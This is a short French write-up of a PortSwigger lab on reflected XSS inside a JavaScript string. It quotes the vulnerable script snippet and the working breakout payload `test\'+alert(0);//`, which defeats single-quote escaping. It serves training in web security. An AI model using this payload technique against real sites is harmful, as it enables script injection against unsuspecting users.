---
icon: code
---

# XSS dans une chaîne JS — chevrons encodés, guillemets doubles encodés et apostrophe échappée

### Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped" %}

Ce laboratoire contient une vulnérabilité XSS réfléchi : la valeur de recherche est insérée dans une chaîne JavaScript. Les chevrons `<`/`>` et les guillemets doubles sont HTML-encodés, et les apostrophes simples sont échappées. L’objectif : sortir de la chaîne JavaScript et appeler `alert()`.

Extrait du script observé

```javascript
var searchTerms = '&lt;/h1&gt;\'';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
```

Contraintes observées

* L’apostrophe simple est échappée (`\'`).

```javascript
test'
```

<figure><img src="../../.gitbook/assets/{4A8285C4-E127-4A31-B16D-7585B4A66062}.png" alt=""><figcaption></figcaption></figure>

Payload fourni

<figure><img src="../../.gitbook/assets/{458F802C-E1B8-4962-AF17-F842E3C54CCC}.png" alt=""><figcaption></figcaption></figure>

```javascript
test\'+alert(0);//
```

<figure><img src="../../.gitbook/assets/{1A7C064C-CA1F-47FB-8B28-EC859349B43F}.png" alt=""><figcaption></figcaption></figure>
